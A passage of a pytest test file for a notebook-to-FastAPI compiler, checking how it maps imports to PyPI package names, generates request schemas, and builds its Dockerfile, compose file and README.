    assert "timm models (prefetched at build): resnet50" in printed
    assert "dataset:" not in printed and "timm:" not in printed


def test_inspect_report_lists_build_time_additions(tmp_path, capsys):
    from backend.inspector import build_addition_lines, inspect_notebook

    assert build_addition_lines({}) == []
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import cv2\nimport nltk\nfrom nltk.corpus import stopwords\n"
        "from datasets import load_dataset\nDATA = load_dataset('imdb')\n\n"
        "def size(x: int) -> int:\n    return x\n",
    )
    plain = tmp_path / "plain.ipynb"
    _write_notebook_importing(plain, "def add(a: int) -> int:\n    return a\n")

    inspect_notebook(str(notebook), str(tmp_path / "out"))
    report = capsys.readouterr().out
    inspect_notebook(str(plain), str(tmp_path / "out2"))
    plain_report = capsys.readouterr().out

    assert "Build-time Additions (installed or downloaded into the Docker image):" in report
    assert "- System packages (apt): libgl1, libglib2.0-0" in report
    assert "- Hugging Face datasets (prefetched at build): imdb" in report
    assert "- NLTK data (downloaded at build): stopwords" in report
    assert "Build-time Additions" not in plain_report


def test_timm_prefetch_sees_through_import_aliases_but_not_other_create_models():
    from backend.compiler import hub_model_ids

    cells = [
        "from timm import create_model as cm\nimport timm as t\nfrom pydantic import create_model\n"
        "a = cm('efficientnet_b0', pretrained=True)\n"
        "b = t.create_model('resnet34', pretrained=True)\n"
        "M = create_model('Model', pretrained=True)\n",
    ]

    assert hub_model_ids(cells) == ["timm:efficientnet_b0", "timm:resnet34"]


def test_parameters_named_like_builtin_types_compile_and_keep_their_json_keys(tmp_path):
    """`def f(list: list, str: str = 'x')` crashed the generated app at import
    (the field name shadowed its own annotation inside the request model's
    class body); such fields now live under a `p_` attribute and keep the
    real parameter name as the JSON key."""
    import importlib

    from fastapi.testclient import TestClient

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def shadow(list: list, str: str = 'x', float: float = 1.5, type: str = 't') -> dict:\n"
        "    return {'list': list, 'str': str, 'float': float, 'type': type}\n",
    )
    compile_notebook(str(notebook), str(tmp_path / "shadowpkg"))

    sys.path.insert(0, str(tmp_path))
    try:
        app = importlib.import_module("shadowpkg.app").app
        client = TestClient(app, raise_server_exceptions=False)
        headers = {"X-API-Key": "notebook-to-api-dev-key"}

        ok = client.post("/shadow", json={"list": [1, 2], "float": 2.5}, headers=headers)
        assert ok.status_code == 200, ok.text
        assert ok.json()["result"] == {
            "list": [1, 2], "str": "x", "float": 2.5, "type": "t",
        }

        props = app.openapi()["components"]["schemas"]["ShadowRequest"]["properties"]
        assert {"list", "str", "float", "type"} <= set(props)

        missing = client.post("/shadow", json={}, headers=headers)
        assert missing.status_code == 422
    finally:
        sys.path.remove(str(tmp_path))
        for name in [m for m in sys.modules if m.startswith("shadowpkg")]:
            del sys.modules[name]


def test_none_default_parameters_accept_an_explicit_null_but_still_reject_bad_types(tmp_path):
    """`def f(a: int = None)` accepted omission but answered {"a": null} with
    a 422 although f(a=None) is valid Python; a literal None default now makes
    the field nullable in the request model and the OpenAPI schema."""
    import importlib

    from fastapi.testclient import TestClient

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def pick(a: int = None, b: str = None, c: int = 5) -> list:\n"
        "    return [a, b, c]\n",
    )
    compile_notebook(str(notebook), str(tmp_path / "nonepkg"))

    sys.path.insert(0, str(tmp_path))
    try:
        app = importlib.import_module("nonepkg.app").app
        client = TestClient(app, raise_server_exceptions=False)
        headers = {"X-API-Key": "notebook-to-api-dev-key"}

        omitted = client.post("/pick", json={}, headers=headers)
        assert omitted.json()["result"] == [None, None, 5]

        explicit = client.post("/pick", json={"a": None, "b": None}, headers=headers)
        assert explicit.status_code == 200, explicit.text
        assert explicit.json()["result"] == [None, None, 5]

        assert client.post("/pick", json={"a": 3, "b": "x"}, headers=headers).json()["result"] == [3, "x", 5]
        assert client.post("/pick", json={"a": "nope"}, headers=headers).status_code == 422
        # c has a non-None default, so null is still not a valid value
        assert client.post("/pick", json={"c": None}, headers=headers).status_code == 422

        props = app.openapi()["components"]["schemas"]["PickRequest"]["properties"]
        assert {"type": "null"} in props["a"]["anyOf"]
        assert {"type": "null"} not in props["c"].get("anyOf", [])
    finally:
        sys.path.remove(str(tmp_path))
        for name in [m for m in sys.modules if m.startswith("nonepkg")]:
            del sys.modules[name]


def test_top_level_await_cells_run_at_import_instead_of_breaking_the_app(tmp_path):
    """Jupyter lets a cell `await` at the top level; pasted into a module that
    is a SyntaxError, which used to stop the whole generated app importing.
    Such statements now run to completion in the module namespace, including
    when the import happens inside an already-running event loop (uvicorn)."""
    import asyncio
    import importlib

    from fastapi.testclient import TestClient

    notebook = tmp_path / "nb.ipynb"
    notebook_obj = nbformat.v4.new_notebook()
    notebook_obj.cells = [
        nbformat.v4.new_code_cell(
            "import asyncio\n"
            "async def fetch():\n"
            "    await asyncio.sleep(0)\n"
            "    return 5"
        ),
        nbformat.v4.new_code_cell("base = await fetch()"),
        nbformat.v4.new_code_cell("async def agen():\n    yield 2\n    yield 3"),
        nbformat.v4.new_code_cell("squares = [x * x async for x in agen()]"),
        nbformat.v4.new_code_cell(
            "def add(a: int) -> list:\n    return [a + base, squares]\n"
        ),
    ]
    nbformat.write(notebook_obj, str(notebook))
    compile_notebook(str(notebook), str(tmp_path / "awaitpkg"))

    module_source = (tmp_path / "awaitpkg" / "runtime" / "notebook_module.py").read_text()
    compile(module_source, "notebook_module.py", "exec")  # no SyntaxError

    sys.path.insert(0, str(tmp_path))
    try:
        app = importlib.import_module("awaitpkg.app").app
        response = TestClient(app).post(
            "/add", json={"a": 1}, headers={"X-API-Key": "notebook-to-api-dev-key"}
        )
        assert response.json() == {"result": [6, [4, 9]]}

        for name in [m for m in sys.modules if m.startswith("awaitpkg")]:
            del sys.modules[name]

        async def import_inside_running_loop():
            return importlib.import_module("awaitpkg.app").app

        looped = asyncio.run(import_inside_running_loop())
        assert any(route.path == "/add" for route in looped.routes)
    finally:
        sys.path.remove(str(tmp_path))
        for name in [m for m in sys.modules if m.startswith("awaitpkg")]:
            del sys.modules[name]


def test_idempotency_key_reuse_for_a_different_request_is_refused(tmp_path):
    """A repeat of the *same* call still returns the first task, but reusing
    the key for another body or endpoint used to silently answer with the
    first call's task_id (the new call never ran); it is now a 422."""
    import importlib

    from fastapi.testclient import TestClient

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def train_a(n: int) -> int:\n    return n\n"
        "def train_b(n: int) -> int:\n    return n * 2\n",
    )
    compile_notebook(str(notebook), str(tmp_path / "idempkg"))

    sys.path.insert(0, str(tmp_path))
    try:
        app = importlib.import_module("idempkg.app").app
        client = TestClient(app)
        base = {"X-API-Key": "notebook-to-api-dev-key"}
        keyed = {**base, "Idempotency-Key": "k1"}

        first = client.post("/train_a", json={"n": 1}, headers=keyed)
        assert first.status_code == 200
        task_id = first.json()["task_id"]

        retry = client.post("/train_a", json={"n": 1}, headers=keyed)
        assert retry.status_code == 200 and retry.json()["task_id"] == task_id

        other_body = client.post("/train_a", json={"n": 99}, headers=keyed)
        assert other_body.status_code == 422
        assert "Idempotency-Key" in other_body.json()["detail"]

        other_endpoint = client.post("/train_b", json={"n": 1}, headers=keyed)
        assert other_endpoint.status_code == 422

        fresh = client.post(
            "/train_b", json={"n": 1}, headers={**base, "Idempotency-Key": "k2"}
        )
        assert fresh.status_code == 200 and fresh.json()["task_id"] != task_id
    finally:
        sys.path.remove(str(tmp_path))
        for name in [m for m in sys.modules if m.startswith("idempkg")]:
            del sys.modules[name]


def test_distribution_name_for_import_maps_twenty_three_more_mismatched_import_names(monkeypatch, tmp_path):
    """`import skopt`, `import rest_framework`, `import kafka` and friends were
    written to requirements.txt under the import name -- not a PyPI project,
    or a different one -- failing `pip install` and every `docker build`."""
    from backend import compiler as compiler_module

    monkeypatch.setattr(compiler_module, "_installed_packages_distributions", lambda: {})

    expected = {
        "skopt": "scikit-optimize",
        "bayes_opt": "bayesian-optimization",
        "skfuzzy": "scikit-fuzzy",
        "talib": "TA-Lib",
        "community": "python-louvain",
        "rest_framework": "djangorestframework",
        "kafka": "kafka-python",
        "snowflake": "snowflake-connector-python",
        "OpenGL": "PyOpenGL",
        "whisper": "openai-whisper",
        "Xlib": "python-xlib",
        "jenkins": "python-jenkins",
        "consul": "python-consul",
        "decouple": "python-decouple",
        "gi": "PyGObject",
        "enchant": "pyenchant",
        "pythonjsonlogger": "python-json-logger",
        "snappy": "python-snappy",
        "bson": "pymongo",
        "gridfs": "pymongo",
        "markdown_it": "markdown-it-py",
        "haiku": "dm-haiku",
        "vertexai": "google-cloud-aiplatform",
    }
    for import_name, distribution in expected.items():
        assert compiler_module.distribution_name_for_import(import_name) == distribution

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from skopt import gp_minimize\nimport rest_framework\nfrom kafka import KafkaProducer\n\n"
        "def run(a: int) -> int:\n    return a\n",
    )
    compile_notebook(str(notebook), str(tmp_path / "out"))
    names = {
        line.split("==")[0].strip()
        for line in (tmp_path / "out" / "requirements.txt").read_text().splitlines()
    }
    assert {"scikit-optimize", "djangorestframework", "kafka-python"} <= names
    assert not {"skopt", "rest_framework", "kafka"} & names


def test_recompile_removes_local_modules_the_notebook_no_longer_ships(tmp_path):
    """Dropping `import helper` (or a `%%writefile helper.py` cell) left
    runtime/helper.py -- and any sibling package -- in the output directory
    and in every later Docker image. Only what an earlier compile recorded as
    shipped is removed; files the user put there themselves are kept."""
    import nbformat

    (tmp_path / "mylib").mkdir()
    (tmp_path / "mylib" / "__init__.py").write_text("Y = 2\n")
    notebook_path = tmp_path / "nb.ipynb"
    out = tmp_path / "out"

    def write(*cells):
        notebook = nbformat.v4.new_notebook()
        notebook.cells = [nbformat.v4.new_code_cell(c) for c in cells]
        nbformat.write(notebook, str(notebook_path))

    write(
        "%%writefile helper.py\nX = 1\n",
        "import helper\nimport mylib\n\ndef f(a: int) -> int:\n    return a + helper.X + mylib.Y\n",
    )
    compile_notebook(str(notebook_path), str(out))
    runtime = out / "runtime"
    assert (runtime / "helper.py").exists() and (runtime / "mylib" / "__init__.py").exists()
    (runtime / "mine.py").write_text("USER = 1\n")

    write("def f(a: int) -> int:\n    return a\n")
    compile_notebook(str(notebook_path), str(out))

    assert not (runtime / "helper.py").exists()
    assert not (runtime / "mylib").exists()
    assert not (runtime / ".shipped_modules.json").exists()
    assert (runtime / "mine.py").exists() and (runtime / "notebook_module.py").exists()


def test_var_keyword_annotation_is_enforced_and_documented_like_var_positional(tmp_path):
    """`**kw: str` was always a Dict[str, Any]: {"kw": {"z": 1}} reached the
    notebook function as an int and the OpenAPI schema said any value, while
    `*args: int` already rejected "x" with a 422. Both now follow the
    annotation; an unannotated `**opts` still takes any value."""
    import importlib

    from fastapi.testclient import TestClient

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def typed(a: int, *args: int, **kw: str) -> dict:\n"
        "    return {'a': a, 'args': list(args), 'kw': kw}\n"
        "def untyped(a: int, **opts) -> dict:\n"
        "    return opts\n",
    )
    compile_notebook(str(notebook), str(tmp_path / "kwpkg"))

    sys.path.insert(0, str(tmp_path))
    try:
        app = importlib.import_module("kwpkg.app").app
        client = TestClient(app, raise_server_exceptions=False)
        headers = {"X-API-Key": "notebook-to-api-dev-key"}

        ok = client.post("/typed", json={"a": 1, "args": [2], "kw": {"z": "q"}}, headers=headers)
        assert ok.json()["result"] == {"a": 1, "args": [2], "kw": {"z": "q"}}
        assert client.post("/typed", json={"a": 1, "kw": {"z": 1}}, headers=headers).status_code == 422
        assert client.post("/typed", json={"a": 1, "args": ["x"]}, headers=headers).status_code == 422

        props = app.openapi()["components"]["schemas"]["TypedRequest"]["properties"]
        assert props["kw"]["additionalProperties"] == {"type": "string"}

        mixed = client.post("/untyped", json={"a": 1, "opts": {"n": 1, "s": "x"}}, headers=headers)
        assert mixed.json()["result"] == {"n": 1, "s": "x"}
    finally:
        sys.path.remove(str(tmp_path))
        for name in [m for m in sys.modules if m.startswith("kwpkg")]:
            del sys.modules[name]


def test_compile_keeps_git_and_url_pip_installs_and_installs_git_in_the_image(tmp_path):
    """`%pip install git+https://...` (named by #egg=, `name @ url`, editable
    or bare) was silently dropped from requirements.txt, so the deployed app
    lacked the package; the image also needs git for pip to clone it."""
    from backend.compiler import compile_notebook

    notebook_path = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook_path,
        "%pip install git+https://github.com/a/b.git@v1#egg=bpkg\n"
        "!pip install -e git+https://github.com/a/c.git -q  # needed\n"
        "!pip install 'dpkg @ https://x.io/d.zip' ./local_pkg numpy\n"
        "def f(n: int) -> int:\n    return n\n",
    )
    output_dir = tmp_path / "out"

    compile_notebook(str(notebook_path), str(output_dir))

    lines = (output_dir / "requirements.txt").read_text().splitlines()
    assert "bpkg @ git+https://github.com/a/b.git@v1" in lines
    assert "git+https://github.com/a/c.git" in lines
    assert "dpkg @ https://x.io/d.zip" in lines
    assert "numpy" in lines
    assert not any("local_pkg" in line or "#" in line for line in lines)
    assert "    git \\" in (output_dir / "Dockerfile").read_text()


def test_readme_running_locally_commands_work_from_where_they_say(tmp_path):
    """The README ran `pip install -r requirements.txt` and `uvicorn pkg.app:app`
    as if from one folder, but the app only imports as `pkg` from the folder
    that contains it -- from inside the generated folder, uvicorn died with
    ModuleNotFoundError. Follow the documented block for real."""
    import re
    import subprocess
    import sys
    from backend.compiler import compile_notebook

    notebook_path = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook_path, "def f(n: int) -> int:\n    return n\n")
    output_dir = tmp_path / "work" / "myapp"
    compile_notebook(str(notebook_path), str(output_dir))

    readme = (output_dir / "README.md").read_text()
    block = re.search(r"## Running locally.*?```bash\n(.*?)```", readme, re.DOTALL).group(1)
    commands = [line for line in block.splitlines() if line.strip()]
    assert commands[0] == "cd .."
    assert "pip install -r myapp/requirements.txt" in commands
    assert (output_dir.parent / "myapp" / "requirements.txt").is_file()
    target = re.search(r"uvicorn (\S+):app", block).group(1)

    # `cd ..` from the generated folder, then the uvicorn target must import.
    check = f"import importlib; importlib.import_module({target!r}).app"
    from_parent = subprocess.run(
        [sys.executable, "-c", check], cwd=output_dir.parent, capture_output=True, text=True
    )
    assert from_parent.returncode == 0, from_parent.stderr
    from_inside = subprocess.run(
        [sys.executable, "-c", check], cwd=output_dir, capture_output=True, text=True
    )
    assert from_inside.returncode != 0


def test_docker_image_file_tree_still_starts_and_serves_a_shipped_helper_module(tmp_path):
    """The existing .dockerignore tests only check the file's text. Build the
    image's /app tree for real -- the compiled folder minus what .dockerignore
    excludes, copied to /app/<pkg> as `COPY . <pkg>/` does -- and run the app
    from /app the way the Dockerfile's CMD does, so an ignore pattern that
    swallows a runtime file (a shipped %%writefile helper, the runtime
    package) fails here instead of at `docker run`."""
    import fnmatch
    import shutil
    import subprocess
    import sys
    import textwrap
    import nbformat
    from backend.compiler import compile_notebook

    notebook = nbformat.v4.new_notebook()
    notebook.cells = [
        nbformat.v4.new_code_cell("%%writefile helper.py\ndef dbl(x):\n    return x * 2\n"),
        nbformat.v4.new_code_cell("import helper\ndef double(n: int) -> int:\n    return helper.dbl(n)\n"),
    ]
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "build" / "myapp"
    compile_notebook(str(notebook_path), str(output_dir))
    (output_dir / "__pycache__").mkdir()
    (output_dir / "__pycache__" / "stale.pyc").write_bytes(b"x")

    patterns = [
        line.strip() for line in (output_dir / ".dockerignore").read_text().splitlines()
        if line.strip() and not line.startswith("#")
    ]

    def ignored(relative):
        parts = relative.split("/")
        return any(
            fnmatch.fnmatch(relative, p.rstrip("/")) or any(
                fnmatch.fnmatch(part, p.rstrip("/")) for part in parts[: len(parts) if not p.endswith("/") else -1]
            )
            for p in patterns
        )

    image_app = tmp_path / "image" / "app"
    for source in output_dir.rglob("*"):
        relative = source.relative_to(output_dir).as_posix()
        if source.is_file() and not ignored(relative):
            target = image_app / "myapp" / relative
            target.parent.mkdir(parents=True, exist_ok=True)
            shutil.copy2(source, target)

    assert not (image_app / "myapp" / "Dockerfile").exists()
    assert not (image_app / "myapp" / "__pycache__").exists()
    assert (image_app / "myapp" / "runtime" / "helper.py").is_file()

    script = textwrap.dedent(
        """
        from fastapi.testclient import TestClient
        from myapp.app import app
        client = TestClient(app)
        headers = {"X-API-Key": "notebook-to-api-dev-key"}
        assert client.get("/health").status_code == 200
        response = client.post("/double", json={"n": 21}, headers=headers)
        assert response.status_code == 200 and response.json() == {"result": 42}, response.text
        """
    )
    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=image_app, capture_output=True, text=True, timeout=60
    )
    assert proc.returncode == 0, proc.stderr


def test_recompile_warns_when_generated_files_were_hand_edited(tmp_path, capsys):
    """A hand edit to app.py was replaced by the next compile with no
    notice; the checksum the last compile recorded now flags it on stderr."""
    from backend.compiler import compile_notebook

    notebook_path = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook_path, "def f(n: int) -> int:\n    return n\n")
    out = tmp_path / "out"

    compile_notebook(str(notebook_path), str(out))
    capsys.readouterr()
    compile_notebook(str(notebook_path), str(out))
    assert "were modified since the last compile" not in capsys.readouterr().err

    with open(out / "app.py", "a") as f:
        f.write("\n# hand edit\n")
    compile_notebook(str(notebook_path), str(out))

    assert "were modified since the last compile" in capsys.readouterr().err
    assert "# hand edit" not in (out / "app.py").read_text()


def test_compile_refuses_to_overwrite_a_users_own_files_but_recompiles_its_own_output(tmp_path):
    """`--output .` in a project folder silently replaced the user's own
    README.md / Dockerfile / app.py. A folder holding such files that no
    earlier compile produced is refused untouched; a folder a compile wrote
    (it has .compile_metadata.json) is still recompiled in place."""
    import pytest
    from backend.compiler import compile_notebook

    notebook_path = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook_path, "def f(n: int) -> int:\n    return n\n")

    project = tmp_path / "project"
    project.mkdir()
    (project / "README.md").write_text("MY README")
    (project / "Dockerfile").write_text("MY DOCKERFILE")
    (project / "notes.txt").write_text("unrelated files are fine")

    with pytest.raises(ValueError, match=r"already contains .*Dockerfile.*README\.md"):
        compile_notebook(str(notebook_path), str(project))

    assert (project / "README.md").read_text() == "MY README"
    assert (project / "Dockerfile").read_text() == "MY DOCKERFILE"
    assert not (project / "app.py").exists()

    clean = tmp_path / "clean"
    (clean).mkdir()
    (clean / "notes.txt").write_text("unrelated files are fine")
    compile_notebook(str(notebook_path), str(clean))
    compile_notebook(str(notebook_path), str(clean))  # recompile in place
    assert (clean / "app.py").is_file()


def test_compile_maps_removed_stdlib_modules_to_their_pypi_backports(tmp_path):
    """On Python 3.12/3.13 `import cgi`, `imghdr`, `telnetlib`, `imp` or
    `distutils` are no longer stdlib, and requirements.txt listed those bare
    names -- unrelated or nonexistent PyPI projects -- so the image failed
    at pip install or at import. They map to their backports; on an older
    interpreter they are still stdlib and add nothing."""
    import sys
    from backend.compiler import compile_notebook

    modules = {
        "cgi": "legacy-cgi", "imghdr": "standard-imghdr",
        "telnetlib": "standard-telnetlib", "imp": "zombie-imp",
        "distutils": "setuptools",
    }
    notebook_path = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook_path,
        "import cgi, imghdr, telnetlib, imp, distutils\n"
        "def f(n: int) -> int:\n    return n\n",
    )
    output_dir = tmp_path / "out"

    compile_notebook(str(notebook_path), str(output_dir))

    names = {
        line.split("==")[0].split(" ")[0]
        for line in (output_dir / "requirements.txt").read_text().splitlines()
    }
    for module, distribution in modules.items():
        if module in sys.stdlib_module_names:
            assert distribution not in names or module == "distutils"
            assert module not in names
        else:
            assert distribution in names, module
            assert module not in names or module == distribution


def test_compiled_docker_compose_file_is_valid_for_a_non_ascii_package_name(tmp_path):
    """Compose service names only allow [a-zA-Z0-9._-]; the output folder
    `café` is a valid Python package, but its compose file was rejected
    ("services additional properties 'café' not allowed")."""
    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "café"

    compile_notebook(str(notebook_path), str(output_dir))

    # PyYAML is not in requirements.txt, so read the service key by hand: it is
    # the first two-space-indented line under "services:".
    compose = (output_dir / "docker-compose.yml").read_text(encoding="utf-8").splitlines()
    end = next((i for i, line in enumerate(compose[1:], 1) if line and not line.startswith(" ")), len(compose))
    services = [  # only the "services:" block; a later top-level "volumes:" block has its own entries
        line.strip().rstrip(":") for line in compose[1:end]
        if line.startswith("  ") and not line.startswith("   ")
    ]
    assert compose[0] == "services:"
    assert services == ["caf"]
    assert "café.app:app" in (output_dir / "Dockerfile").read_text(encoding="utf-8")


@pytest.mark.skipif(not sys.platform.startswith("linux"), reason="reads /proc")
def test_dockerfile_cmd_hands_pid_1_to_uvicorn_so_it_receives_sigterm(tmp_path):
    """`CMD ["sh", "-c", "uvicorn ..."]` left the shell as PID 1 with uvicorn
    as its child; a PID 1 shell ignores SIGTERM, so `docker stop` and k8s
    rollouts waited out the grace period and SIGKILLed the server."""
    import json
    import subprocess
    import time

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "svc"
    compile_notebook(str(notebook_path), str(output_dir))

    cmd_line = next(
        line for line in (output_dir / "Dockerfile").read_text(encoding="utf-8").splitlines()
        if line.startswith("CMD ")
    )
    argv = json.loads(cmd_line[len("CMD "):])
    # Stand-in for the real server: it only has to be what the shell launches.
    stub_dir = tmp_path / "bin"
    stub_dir.mkdir()
    stub = stub_dir / "uvicorn"
    stub.write_text("#!/bin/sh\nsleep 30\n", encoding="utf-8")
    stub.chmod(0o755)
    env = dict(os.environ, PATH=f"{stub_dir}{os.pathsep}{os.environ['PATH']}")

    process = subprocess.Popen(argv, env=env)
    try:
        deadline = time.time() + 5
        while time.time() < deadline:
            args = Path(f"/proc/{process.pid}/cmdline").read_bytes().split(b"\0")
            if any(a.endswith(b"uvicorn") for a in args[:2]):
                break
            time.sleep(0.05)
        # The process we started must *be* uvicorn, not `sh -c ...`.
        assert any(a.endswith(b"uvicorn") for a in args[:2]), args
        process.terminate()
        assert process.wait(timeout=5) != 0
    finally:
        process.kill()
        process.wait()


def test_requirements_name_the_pypi_projects_behind_socketio_mysql_paho_and_ffmpeg_imports(tmp_path):
    """`import socketio` / `engineio` / `paho.mqtt` / `mysql.connector` /
    `ffmpeg` went into requirements.txt verbatim: the first three are not
    PyPI projects at all and the last two are unrelated packages."""
    import re

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import socketio\n"
            "import engineio\n"
            "import paho.mqtt.client as mqtt\n"
            "import mysql.connector\n"
            "import ffmpeg\n"
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "svc"

    compile_notebook(str(notebook_path), str(output_dir))

    lines = (output_dir / "requirements.txt").read_text(encoding="utf-8").splitlines()
    names = {re.split(r"[=<>~! ]", line, maxsplit=1)[0].lower() for line in lines if line}
    assert {
        "python-socketio", "python-engineio", "paho-mqtt",
        "mysql-connector-python", "ffmpeg-python",
    } <= names
    assert not names & {"socketio", "engineio", "paho", "mysql", "ffmpeg"}


def test_requirements_name_the_pypi_projects_behind_websocket_cpuinfo_xdg_and_nmap_imports(tmp_path):
    """`import websocket` / `cpuinfo` / `xdg` / `nmap` went into
    requirements.txt verbatim, so `pip install -r` failed or installed an
    unrelated project."""
    import re

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import websocket\nimport cpuinfo\nimport xdg\nimport nmap\n"
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "svc"

    compile_notebook(str(notebook_path), str(output_dir))

    lines = (output_dir / "requirements.txt").read_text(encoding="utf-8").splitlines()
    names = {re.split(r"[=<>~! ]", line, maxsplit=1)[0].lower() for line in lines if line}
    assert {"websocket-client", "py-cpuinfo", "pyxdg", "python-nmap"} <= names
    assert not names & {"websocket", "cpuinfo", "xdg", "nmap"}


def test_requirements_name_the_pypi_projects_behind_pythoncom_past_delta_rpi_bluetooth_surprise_and_fluidsynth_imports(tmp_path):
    """These import names went into requirements.txt verbatim, so `pip
    install -r` failed or installed an unrelated project."""
    import re

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import pythoncom\nfrom past.builtins import basestring\n"
            "import delta\nimport RPi.GPIO\nimport bluetooth\n"
            "import surprise\nimport fluidsynth\n"
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "svc"

    compile_notebook(str(notebook_path), str(output_dir))

    lines = (output_dir / "requirements.txt").read_text(encoding="utf-8").splitlines()
    names = {re.split(r"[=<>~! ]", line, maxsplit=1)[0].lower() for line in lines if line}
    assert {
        "pywin32", "future", "delta-spark", "rpi.gpio", "pybluez",
        "scikit-surprise", "pyfluidsynth",
    } <= names
    assert not names & {
        "pythoncom", "past", "delta", "rpi", "bluetooth", "surprise", "fluidsynth",
    }


def test_compiler_pipeline_generated_app_health_and_ready_answer_head_requests(tmp_path):
    """HEAD /health and HEAD /ready got 405, so monitors probing with HEAD
    read a healthy service as down. They answer 200 now, without adding
    operations to the OpenAPI schema."""

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": "def add(a: int, b: int) -> int:\n    return a + b\n",
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
for path in ("/health", "/ready"):
    assert client.get(path).status_code == 200, path
    head = client.head(path)
    assert head.status_code == 200, (path, head.status_code)
    assert head.content == b"", head.content
    assert "head" not in app.openapi()["paths"][path], path

print("HEAD_HEALTH_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "HEAD_HEALTH_E2E_OK" in proc.stdout


def test_compile_rejects_an_output_dir_named_after_a_package_the_notebook_imports(tmp_path):
    """`--output tensorflow` for a notebook importing tensorflow (not
    installed on the compiling machine) compiled fine, but in the container
    the real package is installed and `import tensorflow.runtime.
    notebook_module` resolves into it, so the app could not start."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import not_installed_demo_pkg.sub\n"
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))

    with pytest.raises(ValueError, match="not_installed_demo_pkg"):
        compile_notebook(str(notebook_path), str(tmp_path / "not_installed_demo_pkg"))

    compile_notebook(str(notebook_path), str(tmp_path / "svc"))
    assert (tmp_path / "svc" / "app.py").exists()
    assert not (tmp_path / "not_installed_demo_pkg" / "app.py").exists()


def test_compiler_pipeline_generated_app_imports_when_the_notebook_turns_warnings_into_errors(tmp_path):
    """The generated app.py computed GENERATED_AT with datetime.utcnow(),
    deprecated since Python 3.12: a notebook doing
    warnings.simplefilter('error') made the DeprecationWarning an exception
    and the compiled app failed to import."""

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "import warnings\n"
                            "warnings.simplefilter('error')\n"
                            "def add(a: int, b: int) -> int:\n    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

# Imported first: the notebook installs warnings.simplefilter('error'), which
# would otherwise also turn Starlette's own "install httpx2" notice (raised
# when TestClient is imported with only httpx installed, as in CI) into a
# failure unrelated to what this test checks.
from fastapi.testclient import TestClient
from generated.app import app, GENERATED_AT

assert GENERATED_AT.endswith("Z") and "T" in GENERATED_AT, GENERATED_AT
client = TestClient(app)
r = client.post(
    "/add", json={{"a": 1, "b": 2}}, headers={{"X-API-Key": "notebook-to-api-dev-key"}}
)
assert r.status_code == 200 and r.json() == {{"result": 3}}, r.text

print("WARNINGS_AS_ERRORS_IMPORT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "WARNINGS_AS_ERRORS_IMPORT_OK" in proc.stdout


